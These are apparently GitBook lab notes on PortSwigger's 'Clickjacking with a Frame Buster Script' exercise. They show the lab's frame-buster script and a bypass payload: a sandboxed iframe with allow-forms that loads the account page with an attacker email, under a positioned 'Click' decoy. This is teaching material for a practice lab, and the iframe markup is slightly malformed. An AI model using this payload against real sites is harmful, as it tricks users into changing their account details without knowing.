---
title: "Clickjacking with Anti Frame Script | PortSwigger"
description: >-
  Clickjacking with Anti Frame Script notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: arrow-pointer
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Clickjacking with Anti Frame Script

### Clickjacking with a Frame Buster Script

{% embed URL="https://portswigger.net/web-security/clickjacking/lab-frame-buster-script" %}

Perform a clickjacking attack that changes the user's email address despite the presence of a "frame buster". The lab is solved when the account email has been changed.

#### Credentials Provided

* User: `wiener`
* Password: `peter`

#### Constat Initial

By trying to display the account page in a classic `<iframe>`, the page returns the following content (example d

{% code overflow="wrap" %}
```html
<iframe src="https://0a74006604f0c1e280f1038e00a10010.web-security-academy.net/my-account?email=wiener"</iframe>
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (368).png" alt=""><figcaption></figcaption></figure>

#### Observed Protection (frame Buster)

The page contains a script that prevents being framed and replaces the body of the document if the page is loaded in a frame:

```javascript
if(top != self) {
 window.addEventListener("DOMContentLoaded", function() {
 document.body.innerHTML = 'This page cannot be framed';
 }, false);
}
```

This mechanism detects when the page is in an iframe and neutralizes the displayed content.

{% code overflow="wrap" %}
```html
<iframe sandbox="allow-forms" src="https://0a74006604f0c1e280f1038e00a10010.web-security-academy.net/my-account?email=jordan@hacked.com"</iframe>
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (371).png" alt=""><figcaption></figcaption></figure>

Example of style and layer of lure used

```javascript
<style>
iframe{
width: 500px;
height: 600px;
}
div{
position: relative;
top: 455px;
left: 80px;
}
</style>
<div>Click</div>
<iframe sandbox="allow-forms" src="https://0a74006604f0c1e280f1038e00a10010.web-security-academy.net/my-account?email=jordan@hacked.com"</iframe>
```

<figure><img src="../../.gitbook/assets/image (372).png" alt=""><figcaption></figcaption></figure>
